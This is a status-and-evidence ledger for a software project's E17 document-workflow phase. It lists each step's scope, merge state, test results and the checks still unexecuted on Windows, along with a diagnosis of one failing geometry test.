# E17 document workflow — status and evidence

Kickoff: [PLAN-E17-kickoff.md](../PLAN-E17-kickoff.md).
Specs: [1A](../specs/1A-save-prompt-save-as-and-autosave.md), [1B](../specs/1B-undo-and-redo-in-every-view.md), [1C](../specs/1C-export-menu-tables-images-and-fields.md), [1D](../specs/1D-guides-and-feedback-forms.md). Plan: [Overview](../specs/plan/overview.md), [Software plan](../specs/plan/software-plan.md).

E17 opened on 2026-11-17 under the owner's instruction to execute the phase 1 and 2 plan with coding agents. No step has been built. Each step lands as one pull request into `agent/e17-e18-integration` from its own `agent/e17/...` branch, and nothing merges to main without the owner. Every row below carries command-verified evidence: a ctest name with its pass line, a vitest file with its count, or a gate's exit status, read from a run on the build machine. A lane report copied in is not evidence. A test that cannot execute on this machine is listed as not executed, never as passed.

Build machine: Linux aarch64, GCC 13.3, CMake 3.28, Ninja 1.11, Node 22.22, native preset `dev-linux-gcc`. Code inside `_WIN32` branches is compile-checked only; `release.ps1`, `run-gpu-gates.ps1` and the `native-msvc` check run on the owner's Windows machine before anything merges to main; `goldens:check` here is a tolerance gate. The kickoff's "Execution environment and gates of record" section has the detail.

## Baseline

| Gate | Command | Result |
| --- | --- | --- |
| Native ctest, main at `195252e` | `ctest --test-dir native/build/dev-linux-gcc --output-on-failure` (preset `dev-linux-gcc`, GPU-labelled tests included) | 242 of 243 pass in 79 s. `plate::adaptive_channels` fails before any change ("Curved channel section is nonconvex; branch/pocket topology is unqualified") and is the one recorded baseline exception. Recorded from the owner's kickoff instruction of 2026-11-17. |
| Web gates | `npm run gates:web` | PASS on main at `195252e` (exit 0, 908 s). Typecheck and lint clean; vitest 135 files, 2069 tests passed; `goldens:check` reports all 48 goldens match, 17 byte-identical and 31 through the off-environment tolerance gate (linux/node22 against win32/node24). `npm ci` installed the dependencies from the lockfile without changing it. Log kept on the build machine at `/home/jiachengliu/cryo-baseline/gates-web.log`. |
| Windows cross-compile | `wincross.sh <worktree>` (mingw-w64 GCC 13, compile and link only) | PASS on main at `195252e`: 763 of 763 build steps, every target including `cryostudio.exe` and all test executables. Two toolchain-level allowances, no source change: forwarding headers for mixed-case Windows includes (CoolProp's `Windows.h`), and `-Wno-error=stringop-overflow` for a GCC 13 libstdc++ false positive in `workshop/primitives.cpp`. Nothing is executed. |

## Milestone ledger

| Step | Scope | Tier | State | Verified evidence |
| --- | --- | --- | --- | --- |
| 1A.1 | α · Document key and newDesign in AppState | [S] | MERGED (PR #90) | `app::document_revision` passes (tests 1, 2 and 3 plus 22 mutation rows, each `documentDirty() == (serializeDesign() != baseline bytes)`); native battery 243 of 244 pass, `plate::adaptive_channels` the one baseline exception; wincross passes. `gates:web` not run (no web file changed). |
| 1A.2 | α · Prompt, title, New, Save As, Exit, demo, lifecycle hooks | [O] | MERGED (PR #91) | `cryostudio::document_session` (tests 6 and 7 without the recent-list and autosave parts), `cryostudio::window_startup` (4), `cryostudio::window_staging` (5), `cryostudio::cli_options` and the two close cases of `gpu::window_lifecycle` (9) pass; native gate 247 of 247; wincross PASSED (re-run after the review fixes in `4b1912c`). Recovery case of 9, recent list and autosave are 1A.3 and 1A.4. |
| 1A.3 | α · Recent files and state dir | [S] | MERGED (PR #103) | PR #103 plus the verification-fix commits on `agent/e17/1a.3-recent-files`. Linux (dev-linux-gcc, this machine): native gate PASSED, 249 of 249; `wincross.sh` PASSED; `cryostudio::document_session`, `cryostudio::cli_options` and `gpu::window_lifecycle` pass, with new cases for a directory and a FIFO at `recent.json`, a partly valid list, an unparseable file, a relative `XDG_STATE_HOME` or `HOME`, an ASCII case twin and a stale entry. Negative control: the directory case fails and the FIFO case hangs (killed by `alarm`) against the old `load()`. Windows evidence is the other session's (w64devkit GCC 16.1, RTX 5080 driver 621.01): standalone parser and session tests, and `gpu::window_lifecycle` passing after `066f1ea`. The `_WIN32` branches compile under wincross only. Accepted deviations: `main.cpp` builds the Windows argument list with `CommandLineToArgvW` (ruling 29), and the README Open Recent and `--state-dir` text moved forward from 1A.6. `gates:web` not run (no web file changed). |
| 1A.4 | α · Autosave and recovery | [O] | MERGED (PR #168) | Branch `agent/e17/1a.4-autosave`, Windows only so far. Test 8 and the autosave part of test 7 in `cryostudio::document_session` pass, and so does 2E test 7's autosave case in `cryostudio::run_history_session`. Test 9's recovery case passed only in a scratch copy of the script with the per-case timeout raised: under ctest `gpu::window_lifecycle` stops at the pre-existing `active_worker` timeout, before that case. Native 298 of 304; all 6 red also fail on the base `9a7aaa21`. Serialize timing: 1,587,823 bytes, median 8.4 to 8.7 ms, interval 60 s. The POSIX branch is not compiled here; Linux verification pending. Linux, wave 28: the POSIX side compiles and runs, native 275 of 275 on the head, test 9 passes under ctest, serialize median 10.10 ms; three reviews, no blocking finding left after refutation; the gaps they found are step 1A.8 ([F] ruling 59). |
| 1A.5 | α · Web minimum | [S] | STRUCK (web frozen, [F] ruling 45) | Not built. |
| 1A.6a | α · The "document state" rule block ([F] ruling 45) | [S] | MERGED (PR #151) | Docs only. One "Document state" list in `CLAUDE.md` and `AGENTS.md` under Architecture; the ruling 26 goldens item fixed in both; `diff <(tail -n +2 CLAUDE.md) <(tail -n +2 AGENTS.md)` prints nothing. Names checked against HEAD by grep. No gate run (docs only). |
| 1A.6 | α · Docs, ledger and manual pass | [S] | NOT STARTED | — |
| 1A.7 | α · Window startup decodes its path arguments once ([F] ruling 53) | [S] | MERGED (PR #166) | `openStartupDesign` (window_staging) decodes `--open` and `--plate-demo` with `nativeArgToUtf8`; the audit of every path flag found three more mismatches (STL size and mesh name in `importStlIntoApp`, `--save-plate-project`, `--check-golden`), fixed the same way. Native 275/275 and wincross pass; nothing run on Windows. |
| 1A.8 | α · Autosave coverage and hardening ([F] ruling 59) | [O] | MERGED (PR #172) | Branch `agent/e17/1a.8-autosave-hardening`, code `b0363fbd`. The shell's tick inputs and Recover moved to `tickWindowAutosave` and `recoverWindowAutosave` and are tested with a real `AppState`; the delete order, `O_CLOEXEC` and the inode check have cases; B1 (starting-name lock), B2 (stale autosave deleted at a clean check), B3 and B4 repaired. 30 mutations each fail a case. Race program `startFailures=0 lostOwnFiles=0` (13 before); 200 of 200 stress runs and 20 of 20 TSan runs clean. Native 275 of 275, wincross passed. Review fix `fdebacfd`: the starting lock is linked into place and no longer replaces a held session lock of the same id. [F]'s fix `b0363fbd`: `rename` is used only when the filesystem has no hard links; native 275 of 275 and wincross passed again on it. `_WIN32` branches compiled only. Merged in wave 29; the gates passed again on the merged tree ([F] ruling 60). `cryostudio::document_session`, which holds its cases, passed in the Windows battery of `b88249c9` on 2026-12-11 (ruling 75); its checks by hand are still owed. |
| 1A.9 | α · Crash recovery is an option ([F] ruling 61) | [O] | MERGED into `agent/e17/wave30` (no pull request; ruling 61 (m)) | Branch `agent/e17/1a.9-crash-recovery-option`, code `0030813c`. `crash-recovery.txt` (on by default) and File > **Autosave for crash recovery**; off: no autosave, meta, lock or folder; switching off deletes them in `finish()` order and retries a failed delete; Recover off discards the candidate. 35 mutations each fail a case; 100 of 100 stress runs and 10 of 10 TSan runs clean (machine under outside load). Native 282 of 282, wincross passed. `_WIN32` branches compiled only at the time; `cryostudio::document_session` and `gpu::window_lifecycle` passed in the Windows battery of `b88249c9` on 2026-12-11 (ruling 75); the checks by hand and in a window are owed. |
| 1A.10 | α · The Windows crash dump holds no design data ([F] ruling 66) | [O] | MERGED into `agent/e17/wave30` (no pull request; ruling 61 (m)) | Branch `agent/e17/1a.10-crash-dump-filtered`, code `20e2daa7`. `kCrashDumpType` 0x1028 (Normal, ThreadInfo, UnloadedModules, FilterMemory) in `crash_handler.hpp`, static-asserted against `<dbghelp.h>`; `minidump_reader` reads a dump bounds-checked; new `cryostudio::crash_dump` passes here with its 13 Windows cases skipped (printed); 12 mutations each fail a case or the build. Native 283 of 283, wincross passed. On Windows `cryostudio::crash_dump` failed at `e729f59f` on 2026-12-10, as relayed (ruling 72); step 1A.11 repairs it, and its re-check passed on 2026-12-11 with a look at a filtered dump in `cdb` (ruling 75). |
| 1A.11 | α · The app filters the stack memory of the Windows crash dump itself ([F] ruling 72) | [O] | MERGED into `agent/e17/wave30` (no pull request; ruling 61 (m)) | Branch `agent/e17/1a.11-crash-dump-own-filter`, head `61ec08e2`, merged as `c13d9a26` (ruling 74). New `minidump_stack_filter.hpp`: a stack word stays only when it points into a module or a thread's stack, every other memory range is set to zero; it refuses a dump it cannot read whole, one in which the stacks of two threads overlap or a range only partly overlaps a stack, one in which a stack or a range to clear overlaps a stream, a thread context or a module's records, and one with more than 4096 threads or modules. The handler writes through a delete-on-close `.tmp` and a `.part` renamed to `.dmp`, keeps no `.dmp` when a step fails, and removes leftovers at start. `cryostudio::crash_dump` passes here with its 23 Windows cases skipped (printed); 73 mutations, 70 fail a case or a sanitizer. Native 283 of 283, wincross passed. On Windows on 2026-12-11 (i9-10900K, `b88249c9`, ruling 75): built with GCC 16.1.0 with no warning, `cryostudio::crash_dump` passed with its 23 Windows cases, the battery 312 of 312, `cdb` gives the same call stacks from a filtered dump as from a library-only one, and leftovers are removed at start. |
| 1B.1 | β · History core with graph, ambient and plate slices | [O] | MERGED (PR #104) | New `app::edit_history` passes (tests 3 and 4, test 8 without the demo replace, the Recording rules, restore staleness, plate wrappers); `app::geometry_document`, `app::app_state`, `cryostudio::plate_panel_model` and `cryostudio::plate_import` pass with no test edited (part of 10); native gate 250 of 250; wincross passes. Route check of test 3 deferred to 1B.3. `gates:web` not run (no web file changed). |
| 1B.2 | β · Document subtree preservation | [O] | MERGED (PR #110) | `app::edit_history` passes tests 1 (delete, save, undo gives S0 byte for byte with `demo1-cond` 2nd and `vendorNote` kept; redo gives S1) and 2 (dirty after the delete, clean after undo with the saved bytes, dirty after redo, through `saveDesignFileAtomic` then `markDocumentSaved`); the 1B.1 cases pass unedited; native gate 255 of 255; wincross passes. The settle before S0 waits for 1B.3's helper. `gates:web` not run (no web file changed). |
| 1B.3 | β · Workshop slice and settled lines | [S] | MERGED (PR #113) | `app::edit_history` passes test 5 (two drags, undo, every line settled; the unflushed case passes only with the settle), the route part of test 3, test 4's tick through the real debounced writeback, the ruling-35 case and the fixture fixpoint check; `app::interaction` passes test 7 (insert waypoint, move tube route, delete waypoint, part drag, gauge change, connect, delete tube, no-move press); `app::routeSync` has the new flag case; negative controls fail as expected; native gate 255 of 255; wincross passes. Builds [F] ruling 35 (`RouteSyncArgs::regenerateAutoRoutes`). `gates:web` not run (no web file changed). |
| 1B.4 | β · Restore order and staleness | [O] | MERGED (PR #117) | `app::edit_history` passes test 6 (a move's undo and redo leave R2 and R5 to publish, bump no revision and leave the plate result current; a data edit's undo marks stale, advances both revisions and R3 and a run started before the undo are discarded), the plate-first case and the unmarked Plate Lab load mirror (one step labelled "Plate edit" for a load and a body edit on a linked cold plate); two 1B.1 assertions moved to the new rule; four negative controls fail as expected; native gate 255 of 255; wincross passes. `gates:web` not run (no web file changed). |
| 1B.5 | β · Shell integration | [S] | MERGED (PR #118) | The shell opens and commits the document transaction (marked commits flush Workshop writes first), the Edit menu and Ctrl+Z, Ctrl+Y and Ctrl+Shift+Z work in every view with step labels, one restore lambda calls `builderEditRestored` and resets Plate Lab only on `plateChanged`, a 4 s top-bar notice names a step made in another view; `cryostudio::builder_view_model` passes test 9, `app::edit_history` passes the demo replace of test 8 and the ruling-32 property; three negative controls fail as expected; window smoke renders 30 frames; native gate 255 of 255; wincross passes. Test 11 (manual) waits for the Windows session. `gates:web` not run (no web file changed). |
| 1B.6 | β · Docs and [F] review | [S] | MERGED (PR #152) | Docs only: README "Editing and undo" section, dated `docs/PLAN-v2.md` amendment, and the `markUserEdit` items inside the `CLAUDE.md` and `AGENTS.md` block (mirror diff empty). Every label, shortcut and bound read from the code at HEAD. Test 11 NOT RUN (owner's). The E17-F1 adversarial review is not part of this branch. Gates not run: docs only. |
| 1B.7 | β · The backing document follows the history and survives a failed save ([F] ruling 49) | [O] | MERGED (PR #161) | `app::edit_history` passes the three U1 cases (a heat source and a generator block with unknown keys, and an STL import over a generated plate, each saved, undone and saved again to S0 byte for byte, redo to S1), the companion's plate rules and K1 (a failed save into a missing folder, then undo: dirty unchanged, then clean with the opened bytes; the control; the block put back by value), each failing without the change (the failed-save-then-undo case only with both fixes reverted, since the plate companion also restores it; the by-value case fails on K1 alone); `app::document_revision` asserts `canUndo()` per row; native gate PASSED (273 of 273); wincross PASSED. |
| 1B.8 | β · A save with a pending transient draft is one step on every path ([F] ruling 49) | [O] | MERGED (PR #162) | `cryostudio::window_startup` drives `commitTransientDraftStep` in the Ctrl+S order, the immediate order and a move and save in one frame (each: one `Edit transient settings` step over the move, clean after the save, undo removes only the draft, two undos remove both, the move's undo has `plateChanged` false) and the probe5 sequence, all failing on the pre-change behaviour; `cryostudio::plate_lab_view_model` covers `clearApplyStatusesAfterRestore`; native gate PASSED (273 of 273); wincross PASSED. |
| 1C.1 | γ · Stamp plumbing | [O] | MERGED (PR #88) | `cryostudio::export_stamp` (tests 1, 2) and `cryostudio::window_async_controller` (test 3) pass; native gate PASSED (only `plate::adaptive_channels` fails); wincross PASSED; plate dump ctests and `cryostudio::workshop_e2e` pass unedited; `release.ps1` edit not executed (Windows only). |
| 1C.2 | γ · CSV builders | [S] | MERGED (PR #95) | `app::csv_format` (test 4), `cryostudio::export_tables` (test 5), `cryostudio::transient_results_model` (test 6), `cryostudio::results_panel_model` and `cryostudio::export_stamp` pass; native gate PASSED (`100% tests passed, 0 tests failed out of 249`, no baseline exception); wincross PASSED. Rulings 18 to 20 applied. Excel list-separator check (D-E17-5) and the `_WIN32` `gmtime_s` branch at runtime not verified here. |
| 1C.3 | γ · Headless twin | [S] | MERGED (PR #106) | `cryostudio::cli_options` (test 9), `cryostudio::export_e2e_plate` (test 10, without the `temperature_field.vtk` line check, [F] ruling 3) and `cryostudio::export_e2e_cycle` (test 11) pass; native gate PASSED (`100% tests passed, 0 tests failed out of 251`); wincross PASSED; no existing test edited apart from `cli_options_test.cpp` (test 9 cases). `_WIN32` `gmtime_s` branch at runtime and the Windows ctest run of the driver not verified here. |
| 1C.4 | γ · VTK writer | [S] | MERGED (PR #107) | `cryostudio::export_field_vtk` (test 7) and `cryostudio::export_e2e_plate` (test 10, now with the `temperature_field.vtk` checks) pass; native gate PASSED (`100% tests passed, 0 tests failed out of 252`); wincross PASSED; coordinates are metres, title `units=m,C` (D-E17-6); only `export_e2e.cmake` edited among existing tests. ParaView / a VTK reader not run here (the vtk wheel install was refused); Windows ctest run not verified. |
| 1C.5 | γ · File > Export menu | [S] | MERGED (PR #128) | `cryostudio::export_tables` (new view-model block) and `cryostudio::export_field_vtk` (ruling 33 title cases) pass, with `export_e2e_plate`, `export_e2e_cycle`, `export_stamp`, `transient_results_model`, `window_async_controller`, `document_session` and `gpu::window_lifecycle` unedited; native gate PASSED (`100% tests passed, 0 tests failed out of 260`); wincross PASSED; window smoke `rendered 60 frames`, `shutdown clean`, no `imgui.ini` in the worktree. Three negative controls fail as they should. No click of File > Export was driven (no test can); acceptance test 12 (manual) waits for the Windows session. Code commit `5be6bca`; the evidence commit on top of it is docs-only. |
| 1C.6 | γ · PNG capture (own PR) | [O] | MERGED (PR #135) | New `cryostudio::png_write` (test 8: crop of a 4x4 buffer to 2x2 in all eight accepted formats, B8G8R8A8, R8G8B8A8, B8G8R8 and R8G8B8 in UNORM and SRGB, red stays (255,0,0), signature and IHDR 2x2 colour type 2, decoded by the test's own inflate and pinned by FNV-1a) and the new PNG block of `cryostudio::export_tables` pass; stb_image_write 1.16 vendored with LICENSE, UPSTREAM.md and a MANIFEST entry, `check-licenses.mjs` GATE PASSED and the notices generator lists it; native gate PASSED (`100% tests passed, 0 tests failed out of 261`, `gpu::window_lifecycle` included); wincross PASSED. A temporary, uncommitted smoke captured a real window and viewport image on llvmpipe here. Acceptance test 12 (manual) and `run-gpu-gates.ps1` wait for the Windows session. Code commit `88070c2`; the evidence commit on top of it is docs-only. |
| 1C.7 | γ · Export corrections after the review ([F] ruling 49) | [O] | MERGED (PR #163) | X1 to X5 fixed on `agent/e17/1c.7-export-corrections` (code `056a7003`, `fdb2a442`, review fixes `bc55625e`, `30e2a93f`): formula cells guarded (`app::csv_format`, `cryostudio::export_tables`), atomic export writes (new `cryostudio::export_write`), cancelled transient stamp line (`cryostudio::transient_results_model`), `docs/export-formats.md` committed, POSIX save dialog (new `cryostudio::file_dialog`) with a replace question for an extended name; native gate 275/275 and wincross PASSED on `30e2a93f`. |
| 1C.8 | γ · Headless export paths are decoded once ([F] ruling 50) | [S] | MERGED (PR #165) | `exportDirectoryExists` (nativeArgToUtf8 then a u8 path) serves the `--export-dir` checks of --run-plate, --run-plate-loop and --run-cycle; `--dump-sweep-csv` decodes the same way and writes through `writeExportFileAtomic`. `cryostudio::export_write` has the directory cases. Native 275/275, wincross passed; the _WIN32 branch only compiles here. |
| 1D.1 | δ · Issue forms | [S] | MERGED (PR #154) | The two forms and `config.yml` under `.github/ISSUE_TEMPLATE/`; test 4 (form structure) built in `cryostudio::help_docs` per ruling 45 (c); test 1 now fails if `.github/ISSUE_TEMPLATE` is absent. Native gate 273 of 273 passed, wincross PASSED, web gate not run (nothing under `src/`). Forms on the New issue page and the D-E17-9 / D-E17-10 owner items are still open. |
| 1D.1b | δ · The forms stop asking which app ([F] ruling 48) | [S] | MERGED (PR #158) | The `app` dropdown is gone from both forms; test 4 of `cryostudio::help_docs` requires no `app` field and no "web app" or "browser" line, and fails when the dropdown is put back (2 FAIL lines recorded). Native gate 273/273 and wincross PASSED. Branch `agent/e17/1d.1b-forms-no-web`. |
| 1D.2 | δ · Help menu, opener, About release line | [S] | MERGED (PR #139) | `cryostudio::help_docs` (test 1) passes: 4-entry table, targets, release name (BOM, malformed, none), release line, the open decision and the Linux act with a recording script; native gate 264 of 264 passed; wincross PASSED; `gpu::window_lifecycle` passed. Test 2 (guide labels) and the docs/user and ISSUE_TEMPLATE file checks wait for 1D.3 and 1D.1. Also ruling 39 (a) and (b) in their own commit. |
| 1D.3 | δ · Guides and README (after 1A, 1B and step 2 merge) | [S] | MERGED (PR #155) | `docs/user/getting-started.md` (866 words, limit 900) and `docs/user/solidworks-export.md` (431, limit 450); README User guides section and native README pointer; `cryostudio::help_docs` now holds test 2 (bold labels equal whole source literals) and test 3 (word limits, relative links, README), built in C++ per ruling 45 (c), and fails when `docs/user` is absent. Native gate 273 of 273 passed, wincross PASSED, web gate not run (nothing under `src/`). Test 9 (a new user solves a plate from the guide) is the owner's and was not run. |
| 1D.4 | δ · Importer and Waterblock pins | [S] | MERGED (PR #132) | Tests 5, 6 and 7 added to `plate_import_test`, `plate_panel_model_test` and `e16_defaults_test`; tests only, no production source. Waterblock exit rise measured 2.3923367888969 K on Linux aarch64 (mixed exit T 302.392336788897 K = 29.24 °C, duty 199.99999999869 W, totalPower 200 W); band 2.3923 K plus or minus 0.02 K, a per-environment pin awaiting the Windows confirming run (E18 ruling 8). Native gate PASSED (260 of 260), wincross PASSED; the three negative controls fail as intended. No draft guide sentence disagrees with a pin; two arithmetic items carried to 1D.3. |
| 1D.7 | δ · Guide and Help corrections after the review ([F] ruling 49) | [S] | MERGED (PR #159) | Section 3 split by route (generator lock, Detach), section 4 drops the Link step, `releaseName` refuses control characters and names over 200 bytes; help_docs and 273/273 native tests pass, wincross passes. |
| 1D.8 | δ · The bath templates meet their resolution target ([F] ruling 51) | [O] | MERGED (PR #164) | Built code, each run twice with identical output: `ln2-pot`, `dry-ice-pot`, `novec-immersion` and `water-vacuum-bath` end their first run TargetMet with no `E16_RESOLUTION_UNMET` (5, 3, 4 and 5 levels; 14236, 6364, 5164 and 15496 cells; 6.5, 3.1, 1.9 and 8.6 s), every observable equal to the emulation of ruling 51 within the 1e-5 K it was printed at; Waterblock, 404a and `cold-plate-parallel` unchanged at the precision of the recorded runs; native 275 of 275 and wincross pass on code commit `f4653efa` and again on review-fix commit `fa028dc2`. |
| 1D.9 | δ · The Waterblock and the parallel cold plate become Uniform templates ([F] ruling 52) | [O] | MERGED (PR #167) | Built code on Linux aarch64: `waterblock` is created Uniform at 0.25 mm (364.7475 K, 2.1 s, 542,720 solid voxels, 0.21 K below 0.125 mm) and `cold-plate-parallel` Uniform at 0.5 mm (343.9321 K, 2.4 s, 312,320 voxels, 0.14 K below 0.25 mm), each with a notice; neither first run carries `E16_RESOLUTION_UNMET` or `E16_RESOURCE_LIMIT`; exit rise 2.39234 K inside its pin; the former Waterblock Adaptive policy runs as an explicit case; native 275/275 and wincross passed on `f2c390f0`. Second part: the Waterblock template authors a solid-cell cap of 1,200,000, so its grid line (614,400 cells) shows no cap note, and its first run is also accepted at the default cap; the fixed "Voxels under 0.5 mm" caution is removed; no Uniform template shows a cap note and the voxel advisor offers nothing on either template as created (`cryostudio::plate_panel_model`); native 275/275 and wincross passed on `28f3352e`. Third part (ruling 55): every template creation sets its own voxel size and cell caps; 121 ordered template pairs match a fresh creation on size, caps, discretization, cap note and notice (41 checks fail without the fix); carried older fields recorded; native 275/275 and wincross passed on `ef3b0bc4`. |
| 1D.5 | δ · Packaging and release notes | [S] | MERGED (PR #169) | `release.ps1` copies `docs\user\*.md` flat into `<pkg>\docs` before `RELEASE.json` is written and fails closed when `getting-started.md` or `solidworks-export.md` is missing; the `notes` value says the window needs a Vulkan driver and solves run on the CPU by default; `docs/RELEASE-NOTES.md` has the Unreleased entry. Script parses with 0 errors; the copy block ran in isolation (copies both guides, fails closed on an empty source); `npm run gates:web` passed on code commit `1dadfaa7`. The full release lane was NOT executed (waits for the owner's version and a Vulkan 1.2 driver); the packaged-exe Help and About checks wait for it. Linux, wave 28: native 275 of 275 and the web gate pass on the head; one review, approved; three wording corrections in `a5c5d882` ([F] ruling 59). |
| 1D.10 | δ · The getting-started guide is trimmed (owner decision of 2026-11-25; [F] ruling 58) | [S] | MERGED (PR #170) | `docs/user/getting-started.md` goes from 898 to 744 words by the count of `cryostudio::help_docs`, with the accuracy caveat of ruling 56 added. Trimmed by a Haiku agent as the owner asked, checked by a Sonnet agent over three rounds, then edited by [F]. The limit in the test falls from 900 to 800. `ctest -R cryostudio::help_docs`: passed; with the limit set to 744 it fails with "744 words". Not verified: nobody has followed the trimmed guide in the app. |
| 1D.11 | δ · The 404a template becomes a Uniform template ([F] ruling 61) | [S] | MERGED into `agent/e17/wave30` (no pull request; ruling 61 (m)) | Built code on Linux aarch64: `thermetery-2hp-404a-14900k` is created Uniform at 0.25 mm with a solid-cell cap of 2,000,000 and no total-cell cap; first run ok in 17 to 23 s on a 240 x 240 x 32 grid with 1,484,800 solid voxels, hottest cell 268.3328 K, no resolution or resource warning and no thin-wall warning; with the cap removed it is refused ("Too many solid voxels"); the former Adaptive policy runs as the explicit case `404a-explicit-adaptive`; native 282/282 and wincross passed; not executed on Windows. |
| 1D.12 | δ · Adaptive: floor-sized requests and the budget exit ([F] ruling 61; ruling 57 (d)) | [O] | MERGED into `agent/e17/wave30` (no pull request; ruling 61 (m)) | Built code on Linux aarch64, under [F] ruling 63: on the floor level a marked cell asks for the floor only if the mesher's own `exceedsTarget` (now declared in `adaptive_mesh.hpp`, body unchanged) would split it, and a built floor level ends with its assessment; Adaptive moves to `adaptive-hmm-0.1.3`. Ten cases dumped whole before and after (four bath templates, the two explicit cases, ruling 57 (c) with raised limits, three imports): byte-identical apart from the version and `markedCells` (Waterblock case 7,616 to 3,752 at the floor; ruling 57 (c) 13,904 to 11,130, the same 73,950-cell mesh and "oscillating"). Native gate and wincross passed. Not run on Windows or on the GPU engine. |
| 1D.13 | δ · Help opens the packaged guide in Notepad ([F] ruling 61) | [S] | MERGED into `agent/e17/wave30` (no pull request; ruling 61 (m)) | Pure decision `notepadFallbackParameters`, tested in `cryostudio::help_docs`; 12 mutations tried, 10 fail a named case, 1 aborts the test, 1 is equivalent; Windows act compiled and linked, not run; native 282/282, wincross passed |
| 1D.6 | δ · New-user run-through | [S] | NOT STARTED | — |
| P1 | Platform · Curved-section crossing orientation (fixes `plate::adaptive_channels`) | [O] | MERGED (PR #86) | Crossed edges oriented by axial coordinate, and a point-error term added to the convexity tolerance. `plate::adaptive_channels` passes with 3 new swept-duct cases and an L-section refusal case; native gate 243 of 243 with no exception; wincross PASSED. Windows battery still to run (see the P1 entry below). |
| P2 | Platform · `long double` and epsilon audit | [O] | MERGED (PR #98) | No `long double` left in numerical code: Adaptive geometry and curved sections run in a portable double-double; the shared-vertex and shared-edge excuses, T-junction collinearity and refinement are decided exactly ([F] ruling 21); `algorithmVersion` is `adaptive-hmm-0.1.1`. Wide probe (2,394 rotated and translated preparations): no valid solid refused as self-intersecting, against 26 with the old binary128 code. Cost measured: Adaptive geometry preparation 3.2 to 7.2 times the plain-`double` bound, whole E16 runs 1.0 to 2.1 times, E16 budgets keep their margin. Native gate 245 of 245, wincross PASSED. Audit: [e17-long-double-audit.md](e17-long-double-audit.md). |
| P3 | Platform · Linux build and gate documentation | [S] | MERGED (PR #99) | `native/README.md` gains "Build on Linux" (prerequisites checked against this machine, commands, differences from Windows); `CLAUDE.md` and `AGENTS.md` gain the Linux commands (bodies diff-identical); `-O2` corrected to CMake's default Release `-O3 -DNDEBUG` in four places, wording only. The section was followed from a clean build directory: configure, 785 of 785 build steps, `plate::system` and `canary::fp_contract` pass; native gate 247 of 247; wincross PASSED. Review fixes (commit `cb1e00b`): the golden tolerance note is split into web and native, x86-64 is marked unverified, three wording points. `gates:web` not run (no file under `src/`, `validation/`, `scripts/` or the package files changed). |
| P4 | Platform · mingw-w64 cross-compile check in the repo | [S] | MERGED (PR #92) | `cmake --preset check-mingw-cross` and `cmake --build --preset check-mingw-cross -j 8` build the whole tree (779 of 779 steps, rc 0) with no source change; `dev-linux-gcc` still configures; native gate 246 of 246; wincross PASSED. Compile-only: nothing executed, GCC 13 not 16.1, no MSVC. |
| P5 | Platform · Filtered predicates for the Adaptive geometry ([F] ruling 24) | [O] | MERGED (PR #109) | Ray casting, the nearest-normal search and `triangleBox` decide in `double` under derived static bounds and fall back to the unchanged double-double code; every output bit-identical (117-ctest corpus 503 of 503 records, 2,394-case probe, 30 million adversarial inputs per site with no wrong decision, a filters-off identity case in `plate::adaptive_geometry`); `algorithmVersion` stays `adaptive-hmm-0.1.1`. Preparation 6.3, 3.7, 2.9 times the plain-`double` build before and 1.75, 1.92, 1.30 after; automatic runs 1.45 and 2.07 before, 1.05 and 1.17 after; `e16_defaults` 1.08 then 1.01. Native gate 249 of 249, wincross PASSED. |
| P6 | Platform · Windows repairs to three tests ([F] ruling 59) | [S] | MERGED (PR #171) | Three test files and one CMake line, no product code. Native gate 275 of 275, wincross PASSED; the three named tests pass here. Each repair is argued from the code and NOT EXECUTED ON WINDOWS; the GCC 16.1 compile of `plate_panel_model_test.cpp` is also not verified here. Merged in wave 29 with one more commit, `2a180c47`, which wraps a long line of the test; the gates passed again on the merged tree ([F] ruling 60). The three tests passed by name in the Windows battery of `b88249c9` on 2026-12-11, built with GCC 16.1.0 (ruling 75). |
| W1 | Web freeze · Notice and guard ([F] ruling 45) | [O] | MERGED (PR #156) | Freeze notice in the top bar; `analyzeDesignForFreeze` derives the dropped list from the web's own parse, adoption and save and lists the unsolved blocks by name; Save, Run and Run plate sim refuse in the store and the UI (`plate-generated-serpentine` refused for plate Run and Save); 51 + 4 + 3 new vitest cases; `gates:web` PASSED again on the review-fix commit `8744d68` (138 files, 2128 tests, "All 48 goldens match"); no file under `src/engine/` or `validation/` changed. |
| W2 | Web freeze · The two trees stop reading each other ([F] ruling 45) | [O] | MERGED (PR #157) | Three native tests read copies under `native/tests/fixtures/` (each fails when its copy is edited, passes when the `src/` copy is); `cryostudio::bath_string_parity` deleted (272 tests, all pass); web: copy-parity case, pool cross-engine case and `version.test.ts` deleted (137 files, 2125 tests, 48 goldens match); wincross PASSED. Finish: the two `controls_panel.cpp` wiring pins moved to the new `cryostudio::controls_panel_wiring` (273 tests, all pass; each check shown failing on a scratch copy), their web halves kept, and no test under `src/` reads under `native/` any more; gates passed on the code commit (native 273/273, wincross, web 137 files, 2125 tests, 48 goldens). |

1D.6's run-through is the owner's and the named tester's. An agent fixes the guide from the tester's report, and no agent marks the run-through done.

## Evidence log

Each step appends one dated subsection here when it lands, headed with the step ID, its branch and its pull request. The subsection lists every command the step ran and the output it relied on: the build, the native ctest battery against the baseline, the step's named acceptance tests, `npm run gates:web` where web files changed, and any test that could not execute on this machine with the reason.

### P1 diagnosis — `plate::adaptive_channels` on aarch64 (2026-11-17, before any change)

Diagnosed by an [O] agent on main at `195252e` with instrumented copies built outside the repo. Nothing in the repo was changed.

- Command: `ctest --test-dir native/build/dev-linux-gcc -R 'plate::adaptive_channels' --output-on-failure`. Result: fails, deterministically, with "Curved channel section is nonconvex; branch/pocket topology is unqualified" on the curved-duct cases. The straight-channel cases pass.
- Predicate: `native/libs/plate/src/adaptive_channels.cpp`, `sectionAt` in `curvedCenterline`. For each consecutive triple of section points it forms the turn `(b_0-a_0)(c_1-b_1) - (b_1-a_1)(c_0-b_0)` and rejects a turn of the wrong sign whose magnitude exceeds `512\,\epsilon_{ld}\,(|(b_0-a_0)(c_1-b_1)| + |(b_1-a_1)(c_0-b_0)|)`. That tolerance covers rounding in the turn itself and not error already in the points.
- Source of the error: each crossed edge is ordered by vertex id and interpolated from the lower-id endpoint. On a ruled side wall, edges that share the same endpoint coordinates are interpolated from opposite ends, which is equal in exact arithmetic and rounds differently.
